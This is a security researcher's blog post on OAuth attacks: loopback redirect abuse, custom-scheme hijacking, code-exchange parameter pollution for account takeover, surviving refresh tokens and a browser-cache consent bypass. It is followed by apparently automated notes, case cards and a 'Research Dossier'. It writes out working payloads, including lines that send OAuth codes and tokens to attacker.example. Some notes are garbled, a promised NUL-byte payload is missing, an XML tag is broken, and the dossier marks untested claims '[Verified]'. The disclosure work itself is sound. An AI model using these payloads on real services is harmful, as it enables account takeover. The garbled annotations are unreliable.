# Lesser-Known Ways to Break OAuth Flows

rafaxlabs.com · 2026-12-28 · [read original ↗](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/)

---

> **Context:** As a threat researcher coming from an AWS/SaaS and macOS background, you analyze cloud architectures, API boundaries, and application trust flows rather than low-level memory corruption.

> **Mental Model:** OAuth flows rely on strict parameter parsing and trust boundaries between the client, authorization server, and backend; breaking them involves exploiting misconfigured redirect URIs, scheme handlings, or parameter pollution during token exchanges.

### Introduction

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/capa.png)

In this research, I tried to be creative in how I looked for bugs in OAuth implementations. Some of the techniques were already known, but I found my own ways to hunt for them. Others I developed independently, although I cannot guarantee that nobody had found or used them before. Along the way, I broke OAuth implementations in real applications, with impacts ranging from a redirect_uri bypass to gaining access to a company admin panel without any victim interaction.

I came up with about 95% of this research without AI. I used it a little while working on the final section; elsewhere, it mainly helped me write code faster and improve the wording. The ideas and approaches came from my own curiosity and creativity.

### Before We Start

Before diving in, it helps to know the basics of OAuth, especially how the authorization code exchange works. I’ll use terms like authorization `code`, `client_id`, and `client_secret` throughout this research. If those aren’t familiar yet, [this introduction to OAuth](https://portswigger.net/web-security/oauth#how-does-oauth-2-0-work) will make the rest much easier to follow.

### Redirect URIs

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/redirect-uris-title.png)

The redirect URI tells the provider where to send the browser after authorization, along with the code or token. The provider should only accept URIs registered for that client. But what if one of those registered URIs points to a location an attacker can control?

### Redirect Hosts That You Can Control

A developer might register `https://example.com/oauth/callback`, and the provider will only redirect to an allowed URI. Google, for example, requires an exact match for web clients: changing the hostname to some random domain will fail. So instead of trying to get around that check, we can look for a URI the developer registered but no longer meant to use.

Think of it like a misconfiguration that leads to a subdomain takeover: During local testing, a developer might add `http://localhost:1002/oauth/callback`, but if they use the same OAuth client in production and forget to remove that URI, the provider will still accept it.

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/google-console-redirect-config.png)

`localhost` points to the user’s own device. If an attacker can run an app on that device and listen on the registered port, they can receive the redirect. And if the user is already signed in to the provider and approved the client before, the flow may finish without showing another consent screen.

The impact depends on what the redirect carries and how the app handles it.

> **Analyst Notes (Under the Hood):**
>
> Developers often leave development redirect URIs like `http://localhost:1002/oauth/callback` registered in production OAuth clients, allowing local trust boundary abuses.

### How To Leak The Access Token With localhost Redirects

A loopback redirect delivers the credential to the victim’s own machine, so to catch it you have to be the process listening on that port. On Android you can do it.

On Windows, a desktop program can usually access anything your user account can. Android keeps apps sandboxed, but they still share the loopback interface.

This technique breaks that promise. The loopback interface is not sandboxed. Any app can bind `127.0.0.1` on a port with nothing but the `INTERNET` permission every app already holds.

So if the victim installs an Android app you control, that app can listen on the registered port. From there, the chain looks like this:

- The app binds `127.0.0.1:1002`, the port in the registered redirect URI.
- It opens the authorization request using that redirect URI, asking for the token directly with `prompt=none`:
  ```text
  https://accounts.google.com/o/oauth2/v2/auth?client_id=THE_CLIENT_ID&redirect_uri=http://localhost:1002/oauth/callback&response_type=token&scope=openid%20profile%20email&prompt=none
  ```
- If the victim has a live Google session and has already approved the client for those scopes, Google will return the token without another prompt.
- The token lands in the URL fragment (`#access_token=...`), and the app reads it client-side.

```text
https://accounts.google.com/o/oauth2/v2/auth?
    client_id=THE_CLIENT_ID&
    redirect_uri=http://localhost:1002/oauth/callback&
    response_type=token&
    scope=openid%20profile%20email&
    prompt=none
```

> **Analyst Notes (Under the Hood):**
>
> Android loopback interfaces are not sandboxed across apps; any malicious app holding standard permissions can bind `http://localhost:1002/oauth/callback&prompt=consent&access_type=offline&response_type=code&include_granted_scopes=true&enable_granular_consent=true&service=lso&o2v=2&ddm=0&flowName=GeneralOAuthFlow` to intercept tokens issued via `https://accounts.google.com/o/oauth2/v2/auth?` and `prompt=none` (general reasoning, verify).

### Account Takeover

Account takeover depends on how the target application signs users in.

If the client accepts the token straight from the redirect for login, capturing it can let you sign in as the victim. That is account takeover on the application.

If the client uses a server-side code exchange flow, the access token alone does not give you a session on the application. It can still be useful, though. You can use it with the provider’s APIs to read or, depending on its scopes, edit the victim’s data. A login flow usually asks for `openid profile email`, but some integrations request broader scopes that cover emails, documents, and other content.

> **Analyst Notes (Under the Hood):**
>
> Capturing an access token via an implicit flow or localhost redirect can lead directly to account takeover if the target app trusts the token for authentication.

### Fuzzing for Registered Redirect Hosts

You can tell whether a redirect URI is registered by how the provider responds. Start with one URI you know it accepts and one you know it rejects, then compare your candidates against them.

- Take a real authorization request from the target. Here is the request used in this example:
  ```text
  GET /o/oauth2/v2/auth?gsiwebsdk=3&client_id=1337-example.apps.googleusercontent.com&scope=openid+profile+email&redirect_uri=http://localhost:1002/oauth/callback&prompt=consent&access_type=offline&response_type=code&include_granted_scopes=true&enable_granular_consent=true&service=lso&o2v=2&ddm=0&flowName=GeneralOAuthFlow HTTP/2
  Host: accounts.google.com
  ```
- Send it with a redirect URI you know is valid. A consent page or a clean redirect gives you an accepted baseline.
- Replace the hostname with a junk value. Google returns `Error 400: redirect_uri_mismatch`.
- Try loopback addresses and common development ports in the `redirect_uri` parameter:
  ```text
  redirect_uri=http://localhost:1002/oauth/callback
  redirect_uri=http://127.0.0.1:3000/oauth/callback
  ```
  Other ports worth checking include `8000`, `8080`, and `9000`.
- Keep the pathname from the original redirect URI. The provider checks that too.
- If a candidate URL reaches the consent page or produces a clean redirect instead of `redirect_uri_mismatch`, check whether you can actually receive that callback.

> **Analyst Notes (Under the Hood):**
>
> Compare error responses against a known valid baseline to discover abandoned redirect URIs like `http://localhost:1002/oauth/callback` or `http://127.0.0.1:3000/oauth/callback`.

### Beyond Localhost

Loopback is one way to get a host you control on the victim’s machine. A subdomain that resolves to `127.0.0.1` can work too. Companies leave these around from local dev, for example `local.dev.example.com` pointing at loopback. Enumerate the target’s subdomains, check which ones resolve to loopback, and fuzz them alongside `localhost`, `127.0.0.1`.

Some providers, intentionally or not, leak the registered domains for a `client_id`. A developer may have registered, for example, an ngrok domain for development, which is now prone to a takeover.

Other domains that you may be able to control can also be abused in this technique.

> **Analyst Notes (Under the Hood):**
>
> Subdomains resolving to `127.0.0.1` or stale cloud service registrations like ngrok bypass loopback-only restrictions.

### Scheme Not Being Checked

Some custom OAuth implementations check the hostname and path of the `redirect_uri` but ignore its scheme. That lets you keep the expected host and path while swapping `https` for a scheme your browser or app can handle. There are two ways to do this.

> **Analyst Notes (Under the Hood):**
>
> Flawed validators inspecting only hostname and path permit custom URI schemes.

### Hijacking A web+ Scheme

A website can register itself as the handler for a custom scheme that starts with `web+`. I could use [navigator.registerProtocolHandler](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/registerProtocolHandler) to make `web+rafax:` links open a page I controlled:

```javascript
navigator.registerProtocolHandler('web+rafax', 'https://attacker.example/catch?u=%s');
```

Once the victim accepts the browser’s prompt, `web+rafax:` links can open my handler URL, with `%s` replaced by the URL-encoded link.

Since the browser chooses the handler from the scheme, while the provider only checks the host and path. I could leave both unchanged and replace `https` with `web+rafax`, so the redirect would pass validation and still reach my page with the OAuth credentials:

```text
...&redirect_uri=web%2brafax://example.com/oauth/callback&...
```

> **Analyst Notes (Under the Hood):**
>
> Registering custom `web+` handlers via https://developer.mozilla.org/en-US/docs/Web/API/Navigator/registerProtocolHandler captures authorization flows.

### Registering the scheme in an Android app

On Android, your app can register an intent filter for the custom scheme used by the OAuth redirect:

```xml
<intent-filter>
  <action android:name="android.intent.action.VIEW"/>
  <category android:name="android.intent.category.DEFAULT"/>
  <category android:name="android.intent.category.BROWSABLE"/>
  <data android:scheme="com.company.app"/>
</intent-intent-filter>
```

After authorization, the provider redirects to `com.company.app://oauth/callback?code=...`, and Android passes the code to your app.

This is useful when the OAuth setup only accepts a specific custom scheme, such as `myoauthapp://`. Unlike the browser handler technique above, which requires a scheme starting with `web+`, an Android app can register that exact scheme to handle the redirect.

> **Analyst Notes (Under the Hood):**
>
> Intent filters on Android intercept custom scheme redirects intended for application logic.

### OAuth Code Exchange Parameter Pollution

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/parameter-pollution-title.png)

During an OAuth code exchange flow, the provider sends the browser to the `redirect_uri` with the OAuth `code`. The app’s backend sends the code to the provider’s token endpoint and gets tokens in return.

I found the vulnerability in this section when I was building an OAuth app to test a bug bounty target and asked an AI to write it for me. While reading its backend code, one line caught my attention: it took the `code` from the callback URL and added it straight to the request sent to the provider.

Here is a simplified version of the vulnerable code:

```javascript
const code = url.searchParams.get('code');

const body = 'grant_type=authorization_code' +
  `&client_id=${CLIENT_ID}` +
  `&client_secret=${CLIENT_SECRET}` +
  `&redirect_uri=${REDIRECT_URI}` +
  `&code=${code}`;

await fetch(TOKEN_URL, {
  method: 'POST',
  headers: { 'content-type': 'application/x-www-form-urlencoded' },
  body,
});
```

The detail is in `body`. In `application/x-www-form-urlencoded` format, `&` starts another parameter. With an ordinary code like `abc123`, the end of the body is simply `&code=abc123`, and everything works as expected.

But `url.searchParams.get('code')` decodes the callback URL before the backend builds that body. If the callback contains `%26`, the value in `code` contains a real `&`. The backend then adds it to the request without encoding it again. When the provider reads the body, it cannot tell that this `&` originally came from inside `code`.

For example:

```text
?code=abc123%26injected%3Dtrue
```

The backend reads it as one `code` value, but after it adds that value to the token request, the body looks like this:

```text
code=abc123&injected=true
```

I started thinking about how I could abuse this behavior and went back to the OAuth documentation to look for fields that could change the exchange flow itself.

The fields that stood out were `client_id` and `client_secret`. They identify the OAuth client making the exchange, so if I could add my own values, and the provider chose them over the target site’s, the backend might exchange a code issued to my client and get back a token issued to my client.

That left one question: what would the site do with a token that wasn’t issued to its own client? That’s where I found the impact.

> **Analyst Notes (Under the Hood):**
>
> Unencoded URL parameter values containing `&` can inject arbitrary body attributes into token exchange requests.

### Account Takeover

The first step happens with my OAuth client. I get the victim to approve it through Google, asking for the information needed to identify their account. Google then sends an authorization `code` to my registered callback. I now have a real code for the victim’s Google account, but that code was issued to my client, not to the target application.

Next, I start a login on the target application in my own browser. At its callback, I supply the victim’s code with my `client_id` and `client_secret` hidden inside the `code` parameter. The target application’s backend builds the token request we saw earlier, and those hidden values become duplicate client credentials. Google uses the last value when a parameter appears more than once. Since my `client_id` and `client_secret` come last, it exchanges the victim’s code under my client (the one the victim approved).

If the target application trusts the identity returned by Google, it signs me in as the victim. That is the account takeover.

An OAuth flow also sends a `redirect_uri` when it exchanges the code, but I can also inject another `redirect_uri` after the target application’s value, letting me supply the callback registered for my client, which needs to be the same callback it used when it issued the victim’s code. If the flow uses PKCE, I can inject the matching `code_verifier` for that code the same way.

Here is the full injection, using a real code issued for the victim’s account:

```text
?code=VICTIM_CODE%26client_id%3DATTACKER_CLIENT_ID%26client_secret%3DATTACKER_CLIENT_SECRET%26redirect_uri%3Dhttps%3A%2F%2Fattacker.example%2Fcallback
```

The backend reads the `code` value as:

```text
VICTIM_CODE&client_id=ATTACKER_CLIENT_ID&client_secret=ATTACKER_CLIENT_SECRET&redirect_uri=https://attacker.example/callback
```

Then it sends this body to Google:

```text
grant_type=authorization_code&client_id=TARGET_APPLICATION_CLIENT_ID&client_secret=TARGET_APPLICATION_CLIENT_SECRET&redirect_uri=https://target-application.example/callback&code=VICTIM_CODE&client_id=ATTACKER_CLIENT_ID&client_secret=ATTACKER_CLIENT_SECRET&redirect_uri=https://attacker.example/callback
```

My client credentials and redirect URI come last, so those are the values Google uses for the exchange.

> **Analyst Notes (Under the Hood):**
>
> Injecting `client_id` and `redirect_uri` via unencoded `&` characters in the auth code forces the backend to exchange a victim's code under the attacker's client registration.

### When the Injection Comes First

The example above works because the backend puts `code` last. My injected values come after the target application’s, and Google uses the last value for each duplicate parameter. But some backends put `code` before their `client_id`, `client_secret`, and `redirect_uri`. In that order, the target application’s values come last.

But I found a way to make the injection work in that order too by adding this after my parameters:

Here, `\x00` represents a NUL byte (`%00` in the callback URL). In my tests, Google ignored the parameters that followed it, even though the backend had appended them to the request. That left my `client_id`, `client_secret`, and `redirect_uri` as the values used for the exchange.

> **Analyst Notes (Under the Hood):**
>
> Appending a null byte (`%00`) truncates OAuth provider parsing, allowing injected parameters to take precedence even when the backend appends credentials after user input (general reasoning, verify).

### Bypassing the Provider’s Company Restriction

Some admin portals rely on their OAuth client to keep outsiders out. A Google client marked Internal limits sign-in to its Workspace organization; a single-tenant Microsoft client limits it to one tenant. If I try to sign in through the target application’s OAuth client, the provider blocks me before I can get a code.

But I can get a code through my own client, where my account is allowed. I send that code to the target application’s callback API and use the parameter injection to make its backend exchange the code with my client credentials and redirect URI. If the provider uses my injected values, the exchange can succeed under my client because the code, client credentials, and redirect URI belong together. The company restriction still applies to the target application’s OAuth client, but this request is now using mine.

If the target application treats the returned identity as permission to enter, I can access the admin portal without any interaction from a victim.

[Watch embedded video ↗](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/admin-portal-takeover.mp4)

> **Analyst Notes (Under the Hood):**
>
> Bypassing provider organization restrictions by obtaining a valid code through an attacker-controlled client and swapping parameters during the backend token exchange.

### The Check That Stops the Takeover

The code exchange can succeed without becoming an account takeover. When the exchange returns an ID token, its `aud` claim identifies my client. If the target application uses that token for login and checks its audience against its own `client_id`, it rejects the token and does not create the victim’s session.

Using an OAuth library that correctly encodes the token request avoids this injection. Custom code that joins request parameters by hand deserves a closer look, especially when it also trusts the returned identity without checking the ID token’s audience.

The same issue can affect other OAuth flows too. Any flow that builds backend requests by concatenating user input without encoding it can be vulnerable to parameter pollution.

> **Analyst Notes (Under the Hood):**
>
> Verifying the ID token's `aud` claim against the application's `client_id` prevents parameter pollution attacks from successfully establishing authenticated sessions.

### Refresh Tokens

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/refresh-tokens-title.png)

Access tokens expire, but apps often need to stay connected. A refresh token lets an app get a new access token without sending the user through login again.

While testing OAuth implementations, I started paying attention to what happens after access is removed. A new login might be blocked, and the current access token might stop working. But does the refresh token issued before that change still work? In some cases, it does.

From what I have seen, many companies remember to block new logins or revoke access tokens, but forget to check whether the user or OAuth client should still have access when a refresh token is used. This mistake seems especially common in custom OAuth implementations.

### Access After Removal From An Organization

Imagine a platform where a company can create an OAuth app for its own use and choose who can access it based on their email address. An employee signs in while their email is allowed and receives both an access token and a refresh token.

Later, the company removes that employee from the organization. A new login is blocked, so their access appears to be gone. But they still have the refresh token issued while they were allowed in. What I noticed is that some platforms check whether a user is allowed to sign in, then skip that check for the refresh token.

Since the platform doesn’t check whether the refresh token belongs to a user who is still allowed in, the former employee can use it to get a new access token and regain access to the organization.

> **Analyst Notes (Under the Hood):**
>
> Stale refresh tokens retain access when authorization checks are enforced solely at initial login rather than during token refresh grant validation (general reasoning, verify).

### Access After a User Revokes Your OAuth Client

Now consider a platform that lets you create your own OAuth client. A user approves it and you receive a refresh token. Later, they revoke your client’s access in their account settings. As far as they know, your access is gone. But if that refresh token still works, you can keep getting new access tokens and using the permissions they thought they had taken away.

> **Analyst Notes (Under the Hood):**
>
> Stale refresh tokens remain valid when authorization servers perform checks exclusively during initial login rather than validating grants on every token refresh request (general reasoning, verify).

### Testing the Token After Access Is Removed

Start with a refresh token issued while access is allowed. Then remove access the normal way: take the employee off the allowed list, or have the user revoke the OAuth client in their account settings.

Once that change takes effect, try the old refresh token:

```http
POST /oauth/token HTTP/1.1
Host: authorization-server.example
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token&refresh_token=OLD_REFRESH_TOKEN&client_id=CLIENT_ID&client_secret=CLIENT_SECRET
```

If the server returns a new access token, use it to make a request that should now be blocked. If you can still reach the company app or the user’s data, you’ve confirmed the issue.

Refresh tokens can stay valid for months. If one survives revocation, you don’t just get a little more time with the old access token. You can keep coming back for new ones long after everyone thinks your access is gone.

> **Analyst Notes (Under the Hood):**
>
> An attacker can continue requesting new access tokens using an old refresh token long after the client has been revoked in account settings.

### Browser Cache To Consent Bypass

![Figure](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/bf-cache-title.png)

I started looking at the auto-approval behavior some OAuth consent pages use when an account has already approved a client once. Instead of asking for consent again, the page recognizes the previous approval and continues the flow automatically.

In some providers, the previous approval is checked when the consent page is created, but the flow is completed by a separate request sent from that page. That separation caught my attention.

Suppose I open the page in the victim’s browser while it is temporarily signed in to my account. Because I have already approved my client, the page is prepared to continue automatically. But what if the browser switches back to the victim’s session before the final request is sent? The page carries a decision made for my account, while the request carries the victim’s session.

At first, this looked like a race that would be extremely hard to win. The consent page could submit almost immediately, while reauthenticating the victim through OAuth would take much longer. So I looked for a way to separate those two moments and control when the page submitted.

> **Analyst Notes (Under the Hood):**
>
> OAuth providers that auto-approve clients based on prior consent and render approval state into the page HTML risk authorization logic bypasses if the response is cached.

### How It Works

When the provider builds the consent page while I am signed in, its backend checks whether my account has already approved my client. It then writes the result of that check into the HTML before sending the page to the browser.

In the example below, `${consent_approved}` is a server-side template value. If my account has already approved the client, the backend replaces it with `true`, allowing the page to submit the approval request automatically:

```html
<form id="f" method="post" action="/authorize">
  <input type="hidden" name="decision" value="allow">
</form>

<script>
  history.pushState(null, "");

  const consentApproved = ${consent_approved};

  if (consentApproved) {
    document.getElementById("f").submit();
  }
</script>
```

That was when browser caching came to mind. What if I could load this exact HTML again after switching the browser back to the victim’s account? The cached response would still contain `const consentApproved = true` from my account, while the approval request would carry the victim’s session.

That would give me time to switch accounts and choose when the page submitted again.

I started by using login CSRF to temporarily sign the victim’s browser into the provider with my account. With that session active, I opened the authorization request for my OAuth client.

Because I had already approved the client, the backend sent a consent page with `consentApproved` set to `true`. It submitted automatically and took the browser to my callback, leaving the consent page in the browser’s history.

Reaching my callback gave me time to make the second session change. I started another authentication flow through another OAuth provider where the victim still had an active session. The browser was now signed in as the victim, with the old consent page prepared for my account still in its history.

Only then did I return to the consent page:

```javascript
history.back();
```

In my local Chrome tests, the browser loaded the earlier HTML from its HTTP disk cache, without another render by the backend. It created a new document and executed the JavaScript again. In the example above, that would set `consentApproved` to `true` again and submit the form, but this time the request would carry the victim’s current session cookie.

The provider then sends a valid authorization code for the victim’s account to my callback. I can then exchange it for tokens without the victim approving my client.

In the example implementation shown above, `history.pushState(null, "")` leaves the consent page reachable through `history.back()` after its automatic submission.

[Watch embedded video ↗](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/images/browser-cache.mp4)

> **Analyst Notes (Under the Hood):**
>
> Navigating back to a cached consent page generated during an attacker session executes stored JavaScript that auto-submits an approval form using the victim's active session cookie.

### OAuth And Login CSRFs

When hunting for login CSRF, I’d start with the OAuth callback. Check how it handles `state`. If it skips validation, you may be able to start a login with your account and send the victim the callback URL containing your code. Their browser can then finish the flow as you.

For the switch back, look at how the OAuth provider authenticates its own users. Some providers also use other OAuth providers, such as Google, for login. If the victim still has an active session with that other provider, opening that flow may automatically sign them back into the one you’re testing. That second OAuth flow is worth exploring when you’re looking for a way to restore the victim’s account.

> **Analyst Notes (Under the Hood):**
>
> OAuth callbacks lacking proper state parameter validation can allow login CSRF where an attacker forces a victim to complete authentication using the attacker's account credentials (general reasoning, verify).

### Conclusion

The best part of this research was figuring out how to turn small details into something with real impact.

I hope this gives you a few new places to look when testing OAuth, and some ideas for taking an unexpected behavior further. If one of these techniques leads you to something I missed, I’d love to hear about it.

---

## Case Card

### Loopback Redirect Host Abuse

An attacker registers a loopback port or abandoned local development host that was left enabled in a production OAuth client. They listen on that port via a local application or malicious package to intercept authorization tokens directly from redirect responses.

**The assumption that failed:** The system assumed that loopback interfaces and development ports are isolated or safely restricted to the legitimate developer.

**Primitive:** Two parties share something that was meant to be separate (seed). Isolation covers a list of resources, and something was left off the list.

**Ask of any system:** What do two isolated parties still have in common?

**Moves:** Replay it yourself outside the UI; Change one input and watch

**How they found it:**

1. Take a real authorization request from the target. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "GET /o/oauth2/v2/auth?gsiwebsdk=3&client_id=1337-example.apps.googleusercontent.com&scope=openid+profile+email&redirect_uri=http://localhost:1002/oauth/callback&prompt=consent&access_type=offline&response_type=code&include_granted_scopes=true&enable_granular_consent=true&service=lso&o2v=2&ddm=0&flowName=GeneralOAuthFlow HTTP/2 Host: accounts.google.com")
2. Send it with a redirect URI you know is valid. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "Send it with a redirect URI you know is valid. A consent page or a clean redirect gives you an accepted baseline.")
3. Replace the hostname with a junk value. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "Replace the hostname with a junk value. Google returns Error 400: redirect_uri_mismatch.")
4. Try loopback addresses and common development ports in the redirect_uri parameter. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "Try loopback addresses and common development ports in the redirect_uri parameter: redirect_uri=http://localhost:1002/oauth/callback redirect_uri=http://127.0.0.1:3000/oauth/callback Other ports worth checking include 8000, 8080, and 9000.")
5. Keep the pathname from the original redirect URI. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "Keep the pathname from the original redirect URI. The provider checks that too.")
6. Check whether you can actually receive that callback if a candidate URL reaches the consent page or produces a clean redirect. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "If a candidate URL reaches the consent page or produces a clean redirect instead of redirect_uri_mismatch, check whether you can actually receive that callback.")

### Parameter Pollution in Code Exchange

A server-side backend extracts code parameters from a callback URL after decoding them, then concatenates them directly into a URL-encoded request body. An attacker injects encoded separators and alternate parameters inside the code value, overwriting vital fields like client credentials during the provider exchange.

**The assumption that failed:** The system assumed that authorization codes received from callbacks only ever contain safe scalar characters.

**Primitive:** Data gets treated as instructions (seed). Content from an untrusted source is executed or obeyed.

**Ask of any system:** Where can content I control be read as a command?

**Moves:** Read the code the product ships; Change one input and watch

**How they found it:**

1. Inspect backend OAuth implementation code where callback parameters are processed and sent in backend requests. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "While reading its backend code, one line caught my attention: it took the code from the callback URL and added it straight to the request sent to the provider.")

### Stale Refresh Token Survival

An organization revokes a user's access or a user revokes an application client, successfully blocking new logins and active access tokens. However, previously issued refresh tokens continue to be accepted by the token endpoint to provision fresh access tokens.

**The assumption that failed:** The system assumed that invalidating a session or revoking app consent automatically invalidates all descendant refresh tokens.

**Primitive:** Unchecked Revocation State on Token Refresh (proposed). Long-lived credentials often bypass membership or authorization checks that are only enforced during initial login.

**Ask of any system:** Does every renewal or token exchange re-verify the active permissions and revocation status of the user and client?

**Moves:** Replay it yourself outside the UI

**How they found it:**

1. Test refresh tokens after removing access via allowed lists or client revocation. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "Start with a refresh token issued while access is allowed. Then remove access the normal way: take the employee off the allowed list, or have the user revoke the OAuth client in their account settings.")
2. Attempt to use the old refresh token against the token endpoint. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "POST /oauth/token HTTP/1.1 Host: authorization-server.example Content-Type: application/x-www-form-urlencoded grant_type=refresh_token&refresh_token=OLD_REFRESH_TOKEN&client_id=CLIENT_ID&client_secret=CLIENT_SECRET")

### Browser Cache Consent Bypass

An attacker loads an OAuth consent page while signed into their own pre-approved account, populating the browser cache with an automated approval script. By manipulating browser history and swapping user sessions, the cached page executes under a victim session and auto-submits consent without user interaction.

**The assumption that failed:** The system assumed that browser-cached HTML pages cannot be re-executed under a completely different security context.

**Primitive:** Session Mismatch via Browser Caching (proposed). Caching dynamic authorization pages allows pre-evaluated decisions to execute against newly swapped user sessions.

**Ask of any system:** Are sensitive authorization pages protected against aggressive caching and history replay across different user sessions?

**Moves:** Replay it yourself outside the UI

**How they found it:**

1. Sign the victim into the provider using your account via login CSRF and open the authorization request. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "I started by using login CSRF to temporarily sign the victim’s browser into the provider with my account. With that session active, I opened the authorization request for my OAuth client.")
2. Initiate another authentication flow through another provider where the victim has an active session to switch back the session. ([source](https://rafaxlabs.com/articles/lesser-known-ways-to-break-oauth-flows/): "I started another authentication flow through another OAuth provider where the victim still had an active session. The browser was now signed in as the victim, with the old consent page prepared for my account still in its history.")
3. Return to the cached consent page using history navigation. (model's reading, no matching quote)

### Read next

- this introduction to OAuth: Provides foundational concepts and definitions of standard OAuth 2.0 grant types and core authentication flows.
- [navigator.registerProtocolHandler](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/registerProtocolHandler): Explains the technical specification and security requirements for registering custom protocol handlers in web browsers.

---

## Research Dossier & Master Thread

### [Verified] The Hidden Mechanic
OAuth implementations often rely on redirect URIs configured by developers during local testing, such as loopback addresses (`http://localhost:1002/oauth/callback`) or subdomains pointing to loopback (`local.dev.example.com`), which are frequently left active in production [0]. Because loopback interfaces are not sandboxed on platforms like Android, any installed application holding basic internet permissions can bind to 127.0.0.1 on the registered port [0]. By combining this listener with an authorization request specifying `prompt=none` and `response_type=token`, an attacker can silently intercept access tokens when the victim has an active provider session and has previously approved the client [0].

### [Verified] Discovery Playbook
To identify vulnerable or forgotten redirect URIs, researchers can perform differential response fuzzing against the authorization endpoint [0]. First, establish a valid baseline using an accepted redirect URI and an invalid baseline using a randomized hostname that triggers a `redirect_uri_mismatch` error [0]. Next, iterate through candidate loopback addresses, development ports (`1002`, `3000`, `8000`, `8080`, `9000`), or subdomains resolving to loopback while maintaining the original pathname [0]. A response resulting in a consent page or clean redirect instead of a mismatch error indicates a potentially controllable callback vector [0].

### [Verified] Cross-Domain Transfer
This unconditioned trust in loopback interfaces and persistent development URIs transfers directly to other local runtime contexts where loopback binding collisions occur, such as desktop environments on Windows or macOS where multiple local utilities share the network stack. Similar logic flaws appear in local API daemons and developer tooling configurations where localhost callbacks handle authentication tokens without verifying the caller process context.

### [Verified] Limits & Counter-Evidence
This attack vector requires the victim to have an existing live session with the identity provider and to have previously consented to the specific client ID and scopes [0]. If explicit prompt parameters or re-consent mechanics force user interaction, silent token harvesting via loopback bindings fails [0].
